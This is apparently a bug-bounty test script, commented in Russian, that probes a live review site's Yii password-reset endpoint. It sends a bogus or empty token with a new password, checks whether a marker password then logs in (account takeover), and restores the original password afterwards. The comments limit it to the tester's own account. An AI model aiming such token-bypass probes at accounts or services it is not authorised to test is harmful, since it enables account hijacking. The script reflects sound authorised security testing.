#!/usr/bin/env python3
# step19_forgot_shape.py — Шаг 19.1: шаг 2 сброса пароля ПРАВИЛЬНОЙ формой Yii.
#
# ПОЧЕМУ: шаг 5.1 проверял шаг 2 так:
#     POST forgot-password?email=..&token=..&password=..   Content-Length: 0
# и получил «Письмо с инструкциями отправлено» -> вывод «шаг 2 недостижим».
# Но контракт из бандла другой (multipart + префикс модели):
#     ForgotPasswordForm[password], [password_confirm], [token], [email]
# Т.е. запрос шага 5.1 до шага 2 не доходил вообще. Проверяем настоящую форму.
#
# ГИПОТЕЗА (критическая): сервер принимает token+password и меняет пароль,
# не проверяя, что token принадлежит этому email -> сброс пароля любого аккаунта.
#
# БЕЗОПАСНОСТЬ: только СВОЙ аккаунт ACC2, только свой email, маркер-пароль,
# путь отката известен (update-password по JWT + логин маркером).
#
# План (минимум auth-запросов — лимит по IP, окно 429 ~12 мин):
#   B0  контроль: логин текущим паролем (200 = исходное состояние)
#   B1  форма, token=<мусор 32>, password=маркер, confirm=маркер
#   B2  форма, token=<пусто>,    password=маркер, confirm=маркер
#   B3  логин МАРКЕРОМ  -> 200 = ATO подтверждён
#   B4  откат (если нужен) + финальный логин текущим паролем
#
# Сообщение шага 1 = «Письмо с инструкциями отправлено» (token проигнорирован).
# Любое ДРУГОЕ сообщение/код = запрос дошёл до шага 2 -> разбирать.
#
# Usage: python3 _tools/step19_forgot_shape.py

import os
import time

import requests

API = os.environ.get("API_BASE", "https://myreviews.dev/v1")
BB = os.environ.get("BB_HEADER", "X-Bug-Bounty: Al_x_Pv")
OUT = "_session/_tmp/step19_forgot_shape.txt"

MARKER = "Zz9!xQ7"
BOGUS = "a" * 32

_l = None


def log(*a):
    s = " ".join(str(x) for x in a) if a else ""
    print(s)
    if _l:
        _l.write(s + "\n")
        _l.flush()


def load_env(path=".env"):
    for raw in open(path, encoding="utf-8"):
        s = raw.strip()
        if not s or s.startswith("#") or "=" not in s:
            continue
        k, v = s.split("=", 1)
        k = k.strip()
        if not k.replace("_", "").isalnum():
            continue
        v = v.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in ('"', "'"):
            v = v[1:-1]
        os.environ.setdefault(k, v)


S = requests.Session()
S.headers.update({"X-Bug-Bounty": BB, "Accept": "application/json"})


def login(label, email, password):
    r = S.post(f"{API}/user/login",
               json={"LoginForm": {"email": email, "password": password}},
               timeout=45)
    txt = r.text
    log(f"  login[{label}] http={r.status_code} {txt[:160]}")
    time.sleep(3)
    return r.status_code, txt


def forgot_form(label, email, token, password, confirm):
    """Правильная форма Yii: multipart + префикс модели, email и в query, и в теле."""
    files = {
        "ForgotPasswordForm[email]": (None, email),
        "ForgotPasswordForm[token]": (None, token),
        "ForgotPasswordForm[password]": (None, password),
        "ForgotPasswordForm[password_confirm]": (None, confirm),
    }
    r = S.post(f"{API}/user/forgot-password",
               params={"email": email},
               files=files,
               timeout=45)
    log(f"  forgot[{label}] http={r.status_code} {r.text[:300]}")
    time.sleep(3)
    return r.status_code, r.text


def main():
    global _l
    os.makedirs("_session/_tmp", exist_ok=True)
    _l = open(OUT, "w", encoding="utf-8")
    load_env()
    EM = os.environ["MR_ACC2_EMAIL"]
    PW = os.environ["MR_ACC2_PASSWORD"]
    T2 = os.environ["MR_ACC2_JWT"]

    log("=== STEP19.1: шаг 2 сброса пароля ПРАВИЛЬНОЙ формой Yii ===")
    log("время:", time.strftime("%Y-%m-%dT%H:%M:%S%z"))
    log(f"аккаунт: ACC2 (свой) | email: {EM[:3]}*** | маркер: {MARKER}")
    log("")

    log("### B0 контроль: текущий пароль работает?")
    st0, _ = login("old", EM, PW)
    if st0 == 429:
        log("!! 429 на контроле — серия прервана, ждать окно лимита")
        _l.close()
        return
    log("")

    log("### B1 форма + МУСОРНЫЙ токен (32 симв.) + маркер")
    st1, tx1 = forgot_form("bogus-token", EM, BOGUS, MARKER, MARKER)
    log("")

    log("### B2 форма + ПУСТОЙ токен + маркер")
    st2, tx2 = forgot_form("empty-token", EM, "", MARKER, MARKER)
    log("")

    log("### B3 проверка: маркер применился?")
    st3, _ = login("marker", EM, MARKER)
    log("")

    ato = (st3 == 200)

    if ato:
        log("!!! МАРКЕР РАБОТАЕТ -> пароль изменён без валидного токена (ATO)")
        log("### B4 откат: логин маркером -> update-password на исходный")
        r = S.post(f"{API}/user/login",
                   json={"LoginForm": {"email": EM, "password": MARKER}}, timeout=45)
        jwt_new = ""
        try:
            jwt_new = ((r.json() or {}).get("data") or {}).get("jwt") or ""
        except Exception:
            pass
        time.sleep(3)
        if jwt_new:
            rr = S.post(f"{API}/user/update-password",
                        headers={"Authorization": f"Bearer {jwt_new}"},
                        files={
                            "UpdatePasswordForm[old_password]": (None, MARKER),
                            "UpdatePasswordForm[password]": (None, PW),
                            "UpdatePasswordForm[password_confirm]": (None, PW),
                        }, timeout=45)
            log(f"  update-password(back) http={rr.status_code} {rr.text[:200]}")
            time.sleep(3)
        else:
            log("  не удалось получить JWT маркера — откат вручную")
    else:
        log("### B4 исходный пароль всё ещё работает? (целостность аккаунта)")
        login("old-after", EM, PW)

    log("")
    log("=== ИТОГ ===")
    log(f"B1 (мусорный токен): http={st1} -> {tx1[:200]}")
    log(f"B2 (пустой токен):   http={st2} -> {tx2[:200]}")
    log(f"B3 логин маркером:   http={st3} -> ATO={'ДА' if ato else 'нет'}")
    _l.close()


if __name__ == "__main__":
    main()
